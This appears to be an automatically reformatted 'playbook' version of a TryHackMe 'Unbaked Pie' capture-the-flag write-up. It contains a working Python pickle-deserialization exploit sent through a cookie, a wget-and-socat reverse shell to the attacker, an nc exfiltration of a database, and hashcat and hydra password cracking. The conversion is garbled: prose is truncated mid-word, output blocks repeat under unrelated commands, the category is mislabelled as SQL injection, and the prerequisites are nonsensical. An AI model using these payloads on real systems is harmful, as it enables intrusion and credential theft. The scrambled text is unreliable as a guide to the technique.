# baked | /

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7E881019977E88B7`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Unbaked-Pie/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Unbaked-Pie/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Unbaked Pie room, you'll learn: Exploiting insecure deserialization in Python pickle library, pivoting and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe Unbaked Pie room, you'll learn: Exploiting insecure deserialization in Python pickle library, pivoting and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for baked | / and recover the flag.

## Prerequisites

- Install: apt install grub-update; apt install nano; apt install vi

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- Service Enumeration (command 2)
- Initial Foothold
- Initial Foothold (command 2)

## Tools

burpsuite, wget, netcat, socat, python, strings, file, tcpdump, hashcat, hydra, git, docker

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: Home page: In here, we see there are some posts that we can view, a search bar, login, signup page. Let's enumerate usernames! Found username: ramsey, wan, oliver Now, we can try to search something: Burp Suite HTTP history: When we clicked the "Search" button, it'll set a new cookie called search_cookie, which is encoded is base64. You can tell It's base64 encoded is because the last 2 characters have =, which is a padding in bas

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|06:51:26]
└> echo 'gASVCAAAAAAAAACMBHRlc3SULg==' | base64 -d | xxd
00000000: 8004 9508 0000 0000 0000 008c 0474 6573 .............tes
00000010: 7494 2e t..
```

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|06:43:48]
└> export RHOSTS={target_ip}

┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|06:43:51]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT STATE SERVICE REASON VERSION
5003/tcp open filemaker? syn-ack ttl 62
| fingerprint-strings: 
| GetRequest: 
| HTTP/1.1 200 OK
| Date: Thu, 12 Jan 2023 22:44:34 GMT
| Server: WSGIServer/0.2 CPython/3.8.6
| Content-Type: text/html; charset=utf-8
| X-Frame-Options: DENY
| Vary: Cookie
| Content-Length: 7453
| X-Content-Type-Options: nosniff
| Referrer-Policy: same-origin
| Set-Cookie: csrftoken=8nLLTsolHivoGxdVET7uPFwbGzlHtDH6fXf6tFHvKS36f9tAOQeMTpXJS5VuJUd0; expires=Thu, 11 Jan 2024 22:44:34 GMT; Max-Age=31449600; Path=/; SameSite=Lax
|

html

|

|

|

|

|

|

|

[Un]baked | /

|

Bootstrap core CSS

|

|

Custom fonts for this template

|

|

|

|

|

|

|

[Un]baked | /

|

Bootstrap core CSS

|

|

Custom fonts for

### enumeration: Service Enumeration (command 2)

As usual, scan the machine for open ports via rustscan! Rustscan: Home page: In here, we see there are some posts that we can view, a search bar, login, signup page. Let's enumerate usernames! Found username: ramsey, wan, oliver Now, we can try to search something: Burp Suite HTTP history: When we clicked the "Search" button, it'll set a new cookie called search_cookie, which is encoded is base64. You can tell It's base64 encoded is because the last 2 characters have =, which is a padding in bas

```py
articles = Article.objects.all().order_by('-date')
 context = {
 'articles': articles
 }
 return render(request, 'homepage/index.html', context)

def article_details(request, slug):
 article = Article.objects.get(slug=slug)
 context = {
 'article': article
 }
 return render(request, 'homepage/post.html', context)

def about(request):
```

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|06:43:48]
└> export RHOSTS={target_ip}

┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|06:43:51]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT STATE SERVICE REASON VERSION
5003/tcp open filemaker? syn-ack ttl 62
| fingerprint-strings: 
| GetRequest: 
| HTTP/1.1 200 OK
| Date: Thu, 12 Jan 2023 22:44:34 GMT
| Server: WSGIServer/0.2 CPython/3.8.6
| Content-Type: text/html; charset=utf-8
| X-Frame-Options: DENY
| Vary: Cookie
| Content-Length: 7453
| X-Content-Type-Options: nosniff
| Referrer-Policy: same-origin
| Set-Cookie: csrftoken=8nLLTsolHivoGxdVET7uPFwbGzlHtDH6fXf6tFHvKS36f9tAOQeMTpXJS5VuJUd0; expires=Thu, 11 Jan 2024 22:44:34 GMT; Max-Age=31449600; Path=/; SameSite=Lax
|

html

|

|

|

|

|

|

|

[Un]baked | /

|

Bootstrap core CSS

|

|

Custom fonts for this template

|

|

|

|

|

|

|

[Un]baked | /

|

Bootstrap core CSS

|

|

Custom fonts for

### exploitation: Initial Foothold

I have a feeling that we need to do something with the search_cookie: Why the decoded base64 string has some weird bytes? After putting different puzzles together, I think this is a serialized Python object! Let's write a python script to figure it out: Yep! The search_cookie indeed using Python library pickle to pickle (serialize). Armed with above information, we can gain RCE (Remote Code Execution). According to HackTricks, we can use the reduce magic method to execute our OS command payload:

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|07:45:17]
└> echo 'gASVCAAAAAAAAACMBHRlc3SULg==' | base64 -d | xxd
00000000: 8004 9508 0000 0000 0000 008c 0474 6573 .............tes
00000010: 7494 2e t..
```

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:18:49]
└> python unpickle.py
[*] Base64 decoded: b'\x80\x04\x95\x08\x00\x00\x00\x00\x00\x00\x00\x8c\x04test\x94.'
[*] Deserialized: test
[*] Before serialized: test
[*] Serialized: b'\x80\x04\x95\x08\x00\x00\x00\x00\x00\x00\x00\x8c\x04test\x94.'
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:36:07]
└> python unpickle.py
[*] Before serialized: 
[*] Serialized: b'\x80\x04\x950\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c\x06system\x94\x93\x94\x8c\x15ping -c 4 {target_ip} \x94\x85\x94R\x94.'
[*] Base64 encoded: b'gASVMAAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjBVwaW5nIC1jIDQgMTAuOS4wLjI1MyCUhZRSlC4='
[*] Sending a GET request to /search, so we can trigger the payload...
[*] Payload sent...
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:40:46]
└> python unpickle.py
[*] Before serialized: 
[*] Serialized: b"\x80\x04\x95\xa7\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c\x06system\x94\x93\x94\x8c\x8cwget http://{target_ip}/socat -O /tmp/socat;chmod +x /tmp/socat;/tmp/socat TCP:{target_ip}:443 EXEC:'/bin/bash',pty,stderr,

### exploitation: Initial Foothold (command 2)

I have a feeling that we need to do something with the search_cookie: Why the decoded base64 string has some weird bytes? After putting different puzzles together, I think this is a serialized Python object! Let's write a python script to figure it out: Yep! The search_cookie indeed using Python library pickle to pickle (serialize). Armed with above information, we can gain RCE (Remote Code Execution). According to HackTricks, we can use the reduce magic method to execute our OS command payload:

```py
#!/usr/bin/env python3

import pickle
from base64 import b64decode
import logging

class Serialization:
 def __init__(self, cookie):
 self.cookie = cookie

 def decodeSearchCookie(self):
 base64Decoded = b64decode(self.cookie)
 logging.info(f'Base64 decoded: {base64Decoded}')

 with open('cookie.txt', 'wb') as file:
 file.write(base64Decoded)

 def deserializeObject(self):
 with open('cookie.txt', 'rb') as file:
 deserializedObject = pickle.load(file)

 logging.info(f'Deserialized: {deserializedObject}')

 def serializeObject(self, serializeContent):
 with open('serialized.txt', 'wb') as file:
 pickle.dump(serializeContent, file)

 logging.info(f'Before serialized: {serializeContent}')

 with open('serialized.txt', 'rb') as file:
 logging.info(f'Serialized: {file.read()}')

def main():
 logging.basicConfig(level=logging.INFO, format='[*] %(message)s')

 cookie = 'gASVCAAAAAAAAACMBHRlc3SULg=='

 serialization = Serialization(cookie)
 serialization.decodeSearchCookie()
 serialization.deserializeObject()

 serializeContent = 'test'
 serialization.serializeObject(serializeContent)

if __name__ == '__main__':
 main()
```

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:18:49]
└> python unpickle.py
[*] Base64 decoded: b'\x80\x04\x95\x08\x00\x00\x00\x00\x00\x00\x00\x8c\x04test\x94.'
[*] Deserialized: test
[*] Before serialized: test
[*] Serialized: b'\x80\x04\x95\x08\x00\x00\x00\x00\x00\x00\x00\x8c\x04test\x94.'
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:36:07]
└> python unpickle.py
[*] Before serialized: 
[*] Serialized: b'\x80\x04\x950\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c\x06system\x94\x93\x94\x8c\x15ping -c 4 {target_ip} \x94\x85\x94R\x94.'
[*] Base64 encoded: b'gASVMAAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjBVwaW5nIC1jIDQgMTAuOS4wLjI1MyCUhZRSlC4='
[*] Sending a GET request to /search, so we can trigger the payload...
[*] Payload sent...
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:40:46]
└> python unpickle.py
[*] Before serialized: 
[*] Serialized: b"\x80\x04\x95\xa7\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c\x06system\x94\x93\x94\x8c\x8cwget http://{target_ip}/socat -O /tmp/socat;chmod +x /tmp/socat;/tmp/socat TCP:{target_ip}:443 EXEC:'/bin/bash',pty,stderr,

### exploitation: Initial Foothold (command 3)

I have a feeling that we need to do something with the search_cookie: Why the decoded base64 string has some weird bytes? After putting different puzzles together, I think this is a serialized Python object! Let's write a python script to figure it out: Yep! The search_cookie indeed using Python library pickle to pickle (serialize). Armed with above information, we can gain RCE (Remote Code Execution). According to HackTricks, we can use the reduce magic method to execute our OS command payload:

```py
#!/usr/bin/env python3

import pickle
from base64 import b64decode, b64encode
import logging
import os
import requests

class Exploit():
 def __reduce__(self):
 return (os.system,("ping -c 4 {target_ip} ",))

class Serialization:
 def __init__(self, cookie):
 self.cookie = cookie

 def decodeSearchCookie(self):
 base64Decoded = b64decode(self.cookie)
 logging.info(f'Base64 decoded: {base64Decoded}')

 with open('cookie.txt', 'wb') as file:
 file.write(base64Decoded)

 def deserializeObject(self):
 with open('cookie.txt', 'rb') as file:
 deserializedObject = pickle.load(file)

 logging.info(f'Deserialized: {deserializedObject}')

 def serializeObject(self, serializeContent, url):
 with open('serialized.txt', 'wb') as file:
 pickle.dump(serializeContent, file)

 logging.info(f'Before serialized: {serializeContent}')

 with open('serialized.txt', 'rb') as file:
 serialized = file.read()
 base64Encoded = b64encode(serialized)
 logging.info(f'Serialized: {serialized}')
 logging.info(f'Base64 encoded: {base64Encoded}')

 finalPayload = {
 'search_cookie': base64Encoded.decode('utf-8')
 }
 
 logging.info(f'Sending a GET request to /search, so we can trigger the payload...')
 requests.get(url, cookies=finalPayload)
 logging.info(f'Payload sent...')

def main():
 logging.basicConfig(level=logging.INFO, format='[*] %(message)s')

 cookie = 'gASVCAAAAAAAAACMBHRlc3SULg=='

 serialization = Serialization(cookie)
 # serialization.decodeSearchCookie()
 # serialization.deserializeObject()

 serializeContent = Exploit()
 url = 'http://unbaked-pie.thm:5003/search'
 serialization.serializeObject(serializeContent, url)

if __name__ == '__main__':
 main()
```

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:18:49]
└> python unpickle.py
[*] Base64 decoded: b'\x80\x04\x95\x08\x00\x00\x00\x00\x00\x00\x00\x8c\x04test\x94.'
[*] Deserialized: test
[*] Before serialized: test
[*] Serialized: b'\x80\x04\x95\x08\x00\x00\x00\x00\x00\x00\x00\x8c\x04test\x94.'
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:36:07]
└> python unpickle.py
[*] Before serialized: 
[*] Serialized: b'\x80\x04\x950\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c\x06system\x94\x93\x94\x8c\x15ping -c 4 {target_ip} \x94\x85\x94R\x94.'
[*] Base64 encoded: b'gASVMAAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjBVwaW5nIC1jIDQgMTAuOS4wLjI1MyCUhZRSlC4='
[*] Sending a GET request to /search, so we can trigger the payload...
[*] Payload sent...
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:40:46]
└> python unpickle.py
[*] Before serialized: 
[*] Serialized: b"\x80\x04\x95\xa7\x00\x00\x00\x00\x00\x00\x00\x8c\x05posix\x94\x8c\x06system\x94\x93\x94\x8c\x8cwget http://{target_ip}/socat -O /tmp/socat;chmod +x /tmp/socat;/tmp/socat TCP:{target_ip}:443 EXEC:'/bin/bash',pty,stderr,

### analysis: Docker root to host ramsey

Let's do some basic enumerations! Found .dockerenv file in /: This indicates that we're inside a docker container. Found SQLite database file in /home/site: Let's transfer it! Table auth_user: User aniqfakhrul is a superuser, let's crack it's password hash: However, it seems like we couldn't crack that hash. Bash history file: As you can see, there is a SSH command, which connecting to {target_ip} (Host) as user ramsey. Let's use nc to scan all open ports: Host {target_ip} open port: 22 Note: The

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:49:34]
└> nc -lnvp 4444 > db.sqlite3

root@8b39a559b296:/home/site# nc {target_ip} 4444 < db.sqlite3
```

**Expected:** root@8b39a559b296:/home# ls -lah /
total 76K
drwxr-xr-x 1 root root 4.0K Oct 3 2020 .
drwxr-xr-x 1 root root 4.0K Oct 3 2020 ..
-rwxr-xr-x 1 root root 0 Oct 3 2020 .dockerenv
[...]
...
root@8b39a559b296:/home/site# ls -lah
total 184K
drwxrwxr-x 1 root root 4.0K Oct 3 2020 .
drwxr-xr-x 1 root root 4.0K Oct 3 2020 ..
drwxrwxr-x 1 root root 4.0K Oct 3 2020 account
drwxrwxr-x 8 root root 4.0K Oct 3 2020 assets
drwxrwxr-x 1 root root 4.0K Oct 3 2020 bakery
-rw-r--r-- 1 root root 148K Oct 3 2020 db.sqlite3
drwxrwxr-x 1 root root 4.0K Oct 3 2020 homepage
-rwxrwxr-x 1 root root 662 Oct 3 2020 manage.py
drwxrwxr-x 2 root root 4.0K Oct 3 2020 media
drwxrwxr-x 3 root root 4.0K Oct 3 2020 templates
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:58:32]
└> echo 'pbkdf2_sha256$216000${Redacted}' > aniqfakhrul.hash

┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:58:39]
└> hashcat -m 10000 aniqfakhrul.hash /usr/share/wordlists/rockyou.txt
[...]
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|09:38:04]
└> hydra -l 'ramsey' -P /usr/share/wordlists/rockyou.txt ssh://{target_ip} -s 2222
[...]
[2222][ssh] host: {target_ip} login: ramsey password: <REDACTED_SECRET>
..

### analysis: Docker root to host ramsey (command 2)

Let's do some basic enumerations! Found .dockerenv file in /: This indicates that we're inside a docker container. Found SQLite database file in /home/site: Let's transfer it! Table auth_user: User aniqfakhrul is a superuser, let's crack it's password hash: However, it seems like we couldn't crack that hash. Bash history file: As you can see, there is a SSH command, which connecting to {target_ip} (Host) as user ramsey. Let's use nc to scan all open ports: Host {target_ip} open port: 22 Note: The

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:50:30]
└> sqlite3 db.sqlite3
SQLite version 3.40.1 2022-12-28 14:03:47
Enter ".help" for usage hints.
sqlite> .tables
auth_group django_admin_log
auth_group_permissions django_content_type
auth_permission django_migrations
auth_user django_session
auth_user_groups homepage_article
auth_user_user_permissions
```

**Expected:** root@8b39a559b296:/home# ls -lah /
total 76K
drwxr-xr-x 1 root root 4.0K Oct 3 2020 .
drwxr-xr-x 1 root root 4.0K Oct 3 2020 ..
-rwxr-xr-x 1 root root 0 Oct 3 2020 .dockerenv
[...]
...
root@8b39a559b296:/home/site# ls -lah
total 184K
drwxrwxr-x 1 root root 4.0K Oct 3 2020 .
drwxr-xr-x 1 root root 4.0K Oct 3 2020 ..
drwxrwxr-x 1 root root 4.0K Oct 3 2020 account
drwxrwxr-x 8 root root 4.0K Oct 3 2020 assets
drwxrwxr-x 1 root root 4.0K Oct 3 2020 bakery
-rw-r--r-- 1 root root 148K Oct 3 2020 db.sqlite3
drwxrwxr-x 1 root root 4.0K Oct 3 2020 homepage
-rwxrwxr-x 1 root root 662 Oct 3 2020 manage.py
drwxrwxr-x 2 root root 4.0K Oct 3 2020 media
drwxrwxr-x 3 root root 4.0K Oct 3 2020 templates
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:58:32]
└> echo 'pbkdf2_sha256$216000${Redacted}' > aniqfakhrul.hash

┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:58:39]
└> hashcat -m 10000 aniqfakhrul.hash /usr/share/wordlists/rockyou.txt
[...]
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|09:38:04]
└> hydra -l 'ramsey' -P /usr/share/wordlists/rockyou.txt ssh://{target_ip} -s 2222
[...]
[2222][ssh] host: {target_ip} login: ramsey password: <REDACTED_SECRET>
..

### analysis: Docker root to host ramsey (command 3)

Let's do some basic enumerations! Found .dockerenv file in /: This indicates that we're inside a docker container. Found SQLite database file in /home/site: Let's transfer it! Table auth_user: User aniqfakhrul is a superuser, let's crack it's password hash: However, it seems like we couldn't crack that hash. Bash history file: As you can see, there is a SSH command, which connecting to {target_ip} (Host) as user ramsey. Let's use nc to scan all open ports: Host {target_ip} open port: 22 Note: The

```bash
sqlite> SELECT username, password, is_superuser FROM auth_user;
aniqfakhrul|pbkdf2_sha256$216000${Redacted}|1
testing|pbkdf2_sha256$216000${Redacted}|0
ramsey|pbkdf2_sha256$216000${Redacted}|0
oliver|pbkdf2_sha256$216000${Redacted}|0
wan|pbkdf2_sha256$216000${Redacted}|0
```

**Expected:** root@8b39a559b296:/home# ls -lah /
total 76K
drwxr-xr-x 1 root root 4.0K Oct 3 2020 .
drwxr-xr-x 1 root root 4.0K Oct 3 2020 ..
-rwxr-xr-x 1 root root 0 Oct 3 2020 .dockerenv
[...]
...
root@8b39a559b296:/home/site# ls -lah
total 184K
drwxrwxr-x 1 root root 4.0K Oct 3 2020 .
drwxr-xr-x 1 root root 4.0K Oct 3 2020 ..
drwxrwxr-x 1 root root 4.0K Oct 3 2020 account
drwxrwxr-x 8 root root 4.0K Oct 3 2020 assets
drwxrwxr-x 1 root root 4.0K Oct 3 2020 bakery
-rw-r--r-- 1 root root 148K Oct 3 2020 db.sqlite3
drwxrwxr-x 1 root root 4.0K Oct 3 2020 homepage
-rwxrwxr-x 1 root root 662 Oct 3 2020 manage.py
drwxrwxr-x 2 root root 4.0K Oct 3 2020 media
drwxrwxr-x 3 root root 4.0K Oct 3 2020 templates
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:58:32]
└> echo 'pbkdf2_sha256$216000${Redacted}' > aniqfakhrul.hash

┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|08:58:39]
└> hashcat -m 10000 aniqfakhrul.hash /usr/share/wordlists/rockyou.txt
[...]
...
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|09:38:04]
└> hydra -l 'ramsey' -P /usr/share/wordlists/rockyou.txt ssh://{target_ip} -s 2222
[...]
[2222][ssh] host: {target_ip} login: ramsey password: <REDACTED_SECRET>
..

### analysis: Host ramsey to host oliver

Again, enumerate. Sudo permission: User ramsey can run /usr/bin/python /home/ramsey/vuln.py as user oliver. System users: Found system user: oliver, ramsey Listening ports: Found local loopback listening port: 36829 User ramsey home directory: vuln.py: Let's break it down: Option 1 is just a calculator, nothing weird Option 2 is interesting, as it has an eval() sink (Dangerous function) Option 3 is just showing the credits, nothing odd Option 4, well, exit the programme That being said, we shoul

```py
ramsey@unbaked:~$ cat vuln.py 
#!/usr/bin/python
# coding=utf-8

try:
 from PIL import Image
except ImportError:
 import Image
import pytesseract
import sys
import os
import time

#Header
def header():
 banner = '''\033[33m 
 (
 )
 __..---..__
 ,-=' / | \ `=-.
 :--..___________..--;
 \.,_____________,./
 

██╗███╗ ██╗ ██████╗ ██████╗ ███████╗██████╗ ██╗███████╗███╗ ██╗████████╗███████╗
██║████╗ ██║██╔════╝ ██╔══██╗██╔════╝██╔══██╗██║██╔════╝████╗ ██║╚══██╔══╝██╔════╝
██║██╔██╗ ██║██║ ███╗██████╔╝█████╗ ██║ ██║██║█████╗ ██╔██╗ ██║ ██║ ███████╗
██║██║╚██╗██║██║ ██║██╔══██╗██╔══╝ ██║ ██║██║██╔══╝ ██║╚██╗██║ ██║ ╚════██║
██║██║ ╚████║╚██████╔╝██║ ██║███████╗██████╔╝██║███████╗██║ ╚████║ ██║ ███████║
╚═╝╚═╝ ╚═══╝ ╚═════╝ ╚═╝ ╚═╝╚══════╝╚═════╝ ╚═╝╚══════╝╚═╝ ╚═══╝ ╚═╝ ╚══════╝
\033[m'''
 return banner

#Function Instructions
def instructions():
 print "\n\t\t\t",9 * "-" , "WELCOME!" , 9 * "-"
 print "\t\t\t","1. Calculator"
 print "\t\t\t","2. Easy Calculator"
 print "\t\t\t","3. Credits"
 print "\t\t\t","4. Exit"
 print "\t\t\t",28 * "-"

def instructions2():
 print "\n\t\t\t",9 * "-" , "CALCULATOR!" , 9 * "-"
 print "\t\t\t","1. Add"
 print "\t\t\t","2. Subtract"
 print "\t\t\t","3. Multiply"
 print "\t\t\t","4. Divide"
 print "\t\t\t","5. Back"
 print "\t\t\t",28 * "-"
 
def credits():
 print "\n\t\tHope you enjoy learning new things - Ch4rm & H0j3n\n"
 
# Function Arithmetic

# Function to add two numbers 
def add(num1, num2): 
 return num1 + num2 
 
# Function to subtract two numbers 
def subtract(num1, num2): 
 return num1 - num2 
 
# Function to multiply two numbers 
def multiply(num1, num2): 
 return num1 * num2 
 
# Function to divide two numbers 
def divide(num1, num2): 
 return num1 / num2 
# Main 
if __name__ == "__main__":
 print header()
 
 #Variables
 OPTIONS = 0
 OPTIONS2 = 0
 TOTAL = 0
 NUM1 = 0
 NUM2 = 0

 while(OPTIONS != 4):
 instructions()
 OPTIONS = int(input("\t\t\tEnter Options >> "))
 print "\033c"
 if OPTIONS == 1:
 instructions2()
 OPTIONS2 = int(input("\t\t\tEnter Options >> "))
 print "\033c"
 if OPTIONS2 == 5:
 continue
 else:
 NUM1 = int(input("\t\t\tEnter Number1 >> "))
 NUM2 = int(input("\t\t\tEnter Number2 >> "))
 if OPTIONS2 == 1:
 TOTAL = add(NUM1,NUM2)
 if OPTIONS2 == 2:
 TOTAL = subtract(NUM1,NUM2)
 if OPTIONS2 == 3:
 TOTAL = multiply(NUM1,NUM2)
 if OPTIONS2 == 4:
 TOTAL = divide(NUM1,NUM2)
 print "\t\t\tTotal >> $",TOTAL
 if OPTIONS == 2:
 animation = ["[■□□□□□□□□□]","[■■□□□□□□□□]", "[■■■□□□□□□□]", "[■■■■□□□□□□]", "[■■■■■□□□□□]", "[■■■■■■□□□□]", "[■■■■■■■□□□]", "[■■■■■■■■□□]", "[■■■■■■■■■□]", "[■■■■■■■■■■]"]

 print "\r\t\t\t Waiting to extract..."
 for i in range(len(animation)):
 time.sleep(0.5)
 sys.stdout.write("\r\t\t\t " + animation[i % len(animation)])
 sys.stdout.flush()

 LISTED = pytesseract.image_to_string(Image.open('payload.png')) 

 TOTAL = eval(LISTED)
 print "\n\n\t\t\tTotal >> $",TOTAL
 if OPTIONS == 3:
 credits()
 sys.exit(-1)
```

**Expected:** ramsey@unbaked:~$ sudo -l
[sudo] password for ramsey: 
Matching Defaults entries for ramsey on unbaked:
 env_reset, mail_badpass,
 secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User ramsey may run the following commands on unbaked:
 (oliver) /usr/bin/python /home/ramsey/vuln.py
...
ramsey@unbaked:~$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
ramsey:x:1001:1001::/home/ramsey:/bin/bash
oliver:x:1002:1002::/home/oliver:/bin/bash

ramsey@unbaked:~$ ls -lah /home
total 16K
drwxr-xr-x 4 root root 4.0K Oct 3 2020 .
drwxr-xr-x 23 root root 4.0K Oct 3 2020 ..
drwxr-xr-x 3 oliver oliver 4.0K Oct 3 2020 oliver
drwxr-xr-x 5 ramsey ramsey 4.0K Oct 6 2020 ramsey
...
ramsey@unbaked:~$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name
tcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN - 
tcp 0 0 127.0.0.1:36829 0.0.0.0:* LISTEN - 
tcp6 0 0 :::5003 :::* LISTEN - 
tcp6 0 0 :::22 :::* LISTEN - 
udp 0 0 0.0.0.0:68 0.0.0.0:* -
...
ramsey@unbaked:~$ ls -lah
total 48K
drwxr-xr-x 5 ramsey ramsey 4.0K Oct 6 2020 .
drwxr-xr-x 4 root root 4.0K Oct 3 2020 ..
-rw------- 1 root root 1 Oct 5 2020 .bash_history
-rw-r-

### analysis: Host ramsey to host oliver (command 2)

Again, enumerate. Sudo permission: User ramsey can run /usr/bin/python /home/ramsey/vuln.py as user oliver. System users: Found system user: oliver, ramsey Listening ports: Found local loopback listening port: 36829 User ramsey home directory: vuln.py: Let's break it down: Option 1 is just a calculator, nothing weird Option 2 is interesting, as it has an eval() sink (Dangerous function) Option 3 is just showing the credits, nothing odd Option 4, well, exit the programme That being said, we shoul

```bash
ramsey@unbaked:~$ sudo -u oliver /usr/bin/python /home/ramsey/vuln.py

 (
 )
 __..---..__
 ,-=' / | \ `=-.
 :--..___________..--;
 \.,_____________,./

██╗███╗ ██╗ ██████╗ ██████╗ ███████╗██████╗ ██╗███████╗███╗ ██╗████████╗███████╗
██║████╗ ██║██╔════╝ ██╔══██╗██╔════╝██╔══██╗██║██╔════╝████╗ ██║╚══██╔══╝██╔════╝
██║██╔██╗ ██║██║ ███╗██████╔╝█████╗ ██║ ██║██║█████╗ ██╔██╗ ██║ ██║ ███████╗
██║██║╚██╗██║██║ ██║██╔══██╗██╔══╝ ██║ ██║██║██╔══╝ ██║╚██╗██║ ██║ ╚════██║
██║██║ ╚████║╚██████╔╝██║ ██║███████╗██████╔╝██║███████╗██║ ╚████║ ██║ ███████║
╚═╝╚═╝ ╚═══╝ ╚═════╝ ╚═╝ ╚═╝╚══════╝╚═════╝ ╚═╝╚══════╝╚═╝ ╚═══╝ ╚═╝ ╚══════╝

 --------- WELCOME! ---------
 1. Calculator
 2. Easy Calculator
 3. Credits
 4. Exit
 ----------------------------
 Enter Options >>
```

**Expected:** ramsey@unbaked:~$ sudo -l
[sudo] password for ramsey: 
Matching Defaults entries for ramsey on unbaked:
 env_reset, mail_badpass,
 secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User ramsey may run the following commands on unbaked:
 (oliver) /usr/bin/python /home/ramsey/vuln.py
...
ramsey@unbaked:~$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
ramsey:x:1001:1001::/home/ramsey:/bin/bash
oliver:x:1002:1002::/home/oliver:/bin/bash

ramsey@unbaked:~$ ls -lah /home
total 16K
drwxr-xr-x 4 root root 4.0K Oct 3 2020 .
drwxr-xr-x 23 root root 4.0K Oct 3 2020 ..
drwxr-xr-x 3 oliver oliver 4.0K Oct 3 2020 oliver
drwxr-xr-x 5 ramsey ramsey 4.0K Oct 6 2020 ramsey
...
ramsey@unbaked:~$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name
tcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN - 
tcp 0 0 127.0.0.1:36829 0.0.0.0:* LISTEN - 
tcp6 0 0 :::5003 :::* LISTEN - 
tcp6 0 0 :::22 :::* LISTEN - 
udp 0 0 0.0.0.0:68 0.0.0.0:* -
...
ramsey@unbaked:~$ ls -lah
total 48K
drwxr-xr-x 5 ramsey ramsey 4.0K Oct 6 2020 .
drwxr-xr-x 4 root root 4.0K Oct 3 2020 ..
-rw------- 1 root root 1 Oct 5 2020 .bash_history
-rw-r-

### analysis: Host ramsey to host oliver (command 3)

Again, enumerate. Sudo permission: User ramsey can run /usr/bin/python /home/ramsey/vuln.py as user oliver. System users: Found system user: oliver, ramsey Listening ports: Found local loopback listening port: 36829 User ramsey home directory: vuln.py: Let's break it down: Option 1 is just a calculator, nothing weird Option 2 is interesting, as it has an eval() sink (Dangerous function) Option 3 is just showing the credits, nothing odd Option 4, well, exit the programme That being said, we shoul

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/Unbaked-Pie)-[2023.01.13|10:01:56]
